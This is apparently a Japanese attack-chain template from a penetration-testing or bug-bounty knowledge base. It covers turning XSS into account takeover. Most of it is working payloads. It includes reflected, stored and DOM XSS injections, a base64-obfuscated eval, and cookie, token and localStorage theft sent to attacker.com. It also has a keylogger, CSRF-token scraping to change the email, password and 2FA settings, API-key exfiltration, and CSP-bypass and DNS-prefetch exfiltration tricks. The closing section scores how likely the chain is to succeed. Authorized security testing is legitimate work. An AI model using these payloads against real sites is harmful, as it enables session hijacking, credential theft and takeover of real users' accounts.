# 攻撃チェーン: XSS → アカウント乗っ取り (ATO)

XSS (Cross-Site Scripting) を起点にセッション窃取やアカウント設定変更を行い、
最終的にアカウント乗っ取りを達成するチェーン。
Stored XSS の場合はワーム化も可能であり、インパクトが飛躍的に増大する。

---

## チェーン概要

```
Step 1: XSS 発見
    │  (Reflected / Stored / DOM-based)
    ▼
Step 2: セッショントークン窃取
    │  (document.cookie / localStorage / sessionStorage)
    ▼
Step 3: CSRF 保護バイパス
    │  (XSS からCSRFトークン取得 → 任意リクエスト送信)
    ▼
Step 4: アカウント設定変更
       (メール変更 / パスワード変更 / 2FA無効化)
```

**単体の評価**: XSS 自体は P3-P2 (low-medium、CSP がある場合は特に低い)
**チェーンの評価**: ATO まで達成すれば P1 (critical)

---

## Step 1: XSS 発見

### パターン 1A: Reflected XSS

```http
# クエリパラメータが反射するエンドポイント
GET /search?q=<script>alert(1)</script> HTTP/1.1
Host: target.com

# HTMLエンコードされている場合のバイパス
GET /search?q="><img src=x onerror=alert(1)> HTTP/1.1
GET /search?q=' autofocus onfocus=alert(1)// HTTP/1.1
GET /search?q=javascript:alert(1)// HTTP/1.1
```

### パターン 1B: Stored XSS

```http
# ユーザープロファイル、コメント、メッセージ等に保存される
POST /api/comments HTTP/1.1
Host: target.com
Content-Type: application/json

{
  "body": "Great post! <img src=x onerror='fetch(\"https://attacker.com/steal?\"+document.cookie)'>"
}

# プロフィール名に埋め込み
PUT /api/users/me HTTP/1.1
Content-Type: application/json

{
  "display_name": "John<script>eval(atob('ZmV0Y2goJ2h0dHBzOi8vYXR0YWNrZXIuY29tL3N0ZWFsP2M9Jytkb2N1bWVudC5jb29raWUp'))</script>"
}
```

### パターン 1C: DOM-based XSS

```javascript
// URL フラグメントを直接DOMに挿入
// 脆弱なコード例:
document.getElementById('output').innerHTML = location.hash.slice(1);

// 攻撃URL:
// https://target.com/page#<img src=x onerror=alert(1)>

// window.name を利用
// 脆弱なコード例:
eval(window.name);

// location.search を利用
// 脆弱なコード例:
var params = new URLSearchParams(location.search);
document.write(params.get('msg'));
```

---

## Step 2: セッショントークン窃取

### パターン 2A: Cookie 窃取

```javascript
// HttpOnly フラグがない場合
fetch('https://attacker.com/steal?c=' + encodeURIComponent(document.cookie));

// 画像タグ経由 (fetch がブロックされる場合)
new Image().src = 'https://attacker.com/steal?c=' + encodeURIComponent(document.cookie);

// Beacon API (ページ遷移時にも送信される)
navigator.sendBeacon('https://attacker.com/steal', document.cookie);
```

### パターン 2B: localStorage / sessionStorage 窃取

```javascript
// JWT が localStorage に保存されている場合
var token = localStorage.getItem('auth_token')
    || localStorage.getItem('jwt')
    || localStorage.getItem('access_token')
    || localStorage.getItem('token');

fetch('https://attacker.com/steal', {
  method: 'POST',
  body: JSON.stringify({
    localStorage: JSON.stringify(localStorage),
    sessionStorage: JSON.stringify(sessionStorage),
    token: token
  })
});
```

### パターン 2C: Service Worker 登録 (永続化)

```javascript
// XSSでService Workerを登録し、全リクエストを傍受
if ('serviceWorker' in navigator) {
  navigator.serviceWorker.register('/sw.js', {scope: '/'})
    .then(function(reg) {
      // sw.js は攻撃者が制御するスクリプト
      // 全リクエスト/レスポンスをプロキシ可能
    });
}
```

### パターン 2D: キーロガー

```javascript
// パスワード入力を傍受
document.addEventListener('keypress', function(e) {
  fetch('https://attacker.com/keylog', {
    method: 'POST',
    body: JSON.stringify({
      key: e.key,
      target: e.target.name || e.target.id,
      url: location.href
    })
  });
});
```

---

## Step 3: CSRF 保護バイパス

XSS が同一オリジンで実行される場合、CSRF 保護は完全にバイパス可能。

### パターン 3A: CSRF トークンの取得

```javascript
// 設定変更ページからCSRFトークンを取得
fetch('/settings')
  .then(r => r.text())
  .then(html => {
    var parser = new DOMParser();
    var doc = parser.parseFromString(html, 'text/html');
    var csrf = doc.querySelector('meta[name="csrf-token"]').content
        || doc.querySelector('input[name="_csrf"]').value
        || doc.querySelector('input[name="csrf_token"]').value;
    return csrf;
  })
  .then(csrf => {
    // CSRFトークンを使ってパスワード変更
    fetch('/api/users/me/password', {
      method: 'PUT',
      headers: {
        'Content-Type': 'application/json',
        'X-CSRF-Token': csrf
      },
      body: JSON.stringify({
        new_password: 'attacker_password_123'
      })
    });
  });
```

### パターン 3B: SameSite Cookie のバイパス

```javascript
// XSSは同一サイトで実行されるため、SameSite=Lax/Strict でもCookieが送信される
// → CSRF保護としてのSameSiteは XSS に対して無効

// 同一オリジンからのfetchはCookieが自動送信される
fetch('/api/settings', {
  method: 'POST',
  credentials: 'include',  // SameSiteに関係なくCookieが含まれる
  headers: {'Content-Type': 'application/json'},
  body: JSON.stringify({email: 'attacker@evil.com'})
});
```

---

## Step 4: アカウント設定変更

### パターン 4A: メールアドレス変更

```javascript
// メールアドレスを攻撃者のものに変更
// → パスワードリセットが攻撃者のメールに届く

async function changeEmail(attackerEmail) {
  // CSRFトークン取得
  let resp = await fetch('/settings');
  let html = await resp.text();
  let csrf = html.match(/csrf[_-]token.*?value="([^"]+)"/)?.[1];

  // メール変更
  await fetch('/api/users/me/email', {
    method: 'PUT',
    headers: {
      'Content-Type': 'application/json',
      'X-CSRF-Token': csrf
    },
    credentials: 'include',
    body: JSON.stringify({email: attackerEmail})
  });

  // パスワードリセット要求
  await fetch('/api/password-reset', {
    method: 'POST',
    headers: {'Content-Type': 'application/json'},
    body: JSON.stringify({email: attackerEmail})
  });
}

changeEmail('attacker@evil.com');
```

### パターン 4B: パスワード直接変更

```javascript
// 現在のパスワード不要でパスワード変更可能な場合
async function changePassword() {
  let resp = await fetch('/settings');
  let html = await resp.text();
  let csrf = html.match(/csrf[_-]token.*?value="([^"]+)"/)?.[1];

  await fetch('/api/users/me/password', {
    method: 'PUT',
    headers: {
      'Content-Type': 'application/json',
      'X-CSRF-Token': csrf
    },
    credentials: 'include',
    body: JSON.stringify({
      new_password: 'attacker_controlled_password'
    })
  });
}
```

### パターン 4C: 2FA 無効化

```javascript
// 2FA を無効化してから パスワード変更
async function disable2FA() {
  let resp = await fetch('/settings/security');
  let html = await resp.text();
  let csrf = html.match(/csrf[_-]token.*?value="([^"]+)"/)?.[1];

  // 2FA無効化
  await fetch('/api/users/me/2fa', {
    method: 'DELETE',
    headers: {'X-CSRF-Token': csrf},
    credentials: 'include'
  });
}
```

### パターン 4D: APIキー生成 (永続的アクセス)

```javascript
// APIキーを生成して攻撃者に送信
async function createAPIKey() {
  let resp = await fetch('/settings/api-keys');
  let html = await resp.text();
  let csrf = html.match(/csrf[_-]token.*?value="([^"]+)"/)?.[1];

  let keyResp = await fetch('/api/users/me/api-keys', {
    method: 'POST',
    headers: {
      'Content-Type': 'application/json',
      'X-CSRF-Token': csrf
    },
    credentials: 'include',
    body: JSON.stringify({name: 'integration'})
  });

  let keyData = await keyResp.json();

  // 攻撃者に送信
  fetch('https://attacker.com/key', {
    method: 'POST',
    body: JSON.stringify(keyData)
  });
}
```

---

## CSP バイパス手法

### CSP が存在する場合のバイパス戦略

```
# CSP例: script-src 'self'

# バイパス 1: JSONP エンドポイント
<script src="/api/jsonp?callback=alert(1)//"></script>

# バイパス 2: Angular.js がロードされている場合
<div ng-app ng-csp>
  <div ng-click="$event.view.alert(1)">click</div>
</div>

# バイパス 3: script-src に unsafe-eval がある場合
<img src=x onerror="eval('alert(1)')">

# バイパス 4: base-uri が制限されていない場合
<base href="https://attacker.com/">
<script src="/malicious.js"></script>

# バイパス 5: CDN が許可されている場合
# script-src 'self' cdn.jsdelivr.net
<script src="https://cdn.jsdelivr.net/gh/attacker/repo/evil.js"></script>

# バイパス 6: object-src が制限されていない場合
<object data="data:text/html,<script>alert(1)</script>"></object>

# バイパス 7: DNS Prefetch でデータ抽出 (スクリプト実行不可の場合)
<link rel=dns-prefetch href=//stolen-data.attacker.com>
```

### CSP をデータ抽出に限定する場合

```javascript
// connect-src が制限されている場合の代替手法

// DNS Prefetch
var link = document.createElement('link');
link.rel = 'dns-prefetch';
link.href = '//' + btoa(document.cookie).replace(/=/g,'') + '.attacker.com';
document.head.appendChild(link);

// img タグ (img-src が開放されている場合)
new Image().src = 'https://attacker.com/steal?d=' + encodeURIComponent(document.cookie);

// WebRTC (ICE candidate でIP漏洩)
var pc = new RTCPeerConnection({iceServers: [{urls: 'stun:attacker.com'}]});
pc.createDataChannel('');
pc.createOffer().then(o => pc.setLocalDescription(o));
```

---

## 仮説エンジンでの活用

### チェーン候補の検出条件

以下の仮説が存在する場合、このチェーンテンプレートを適用:

1. **XSS** (カテゴリ e) が confirmed または confidence > 0.5
2. 以下のいずれかが確認されている:
   - Cookie に HttpOnly フラグがない
   - JWT/セッションが localStorage に保存されている
   - CSP が未設定または弱い
   - パスワード変更に現在のパスワードが不要

### Stored XSS の場合の追加評価

- XSS が他のユーザーに表示される場所 (コメント、プロフィール、メッセージ)
- 影響を受けるユーザー数
- ワーム化の可能性 (XSSペイロードが自己伝播するか)

### confidence の計算

```
chain_confidence = xss_confidence × exploit_success_probability

exploit_success_probability:
  - HttpOnly なし: 0.9 (Cookie窃取はほぼ確実)
  - localStorage JWT: 0.95 (アクセスは容易)
  - CSP あり: 0.3-0.7 (バイパス手法の有無による)
  - 現パスワード不要: 0.8 (パスワード変更が容易)
  - 現パスワード必要: 0.4 (キーロガーが必要)
```
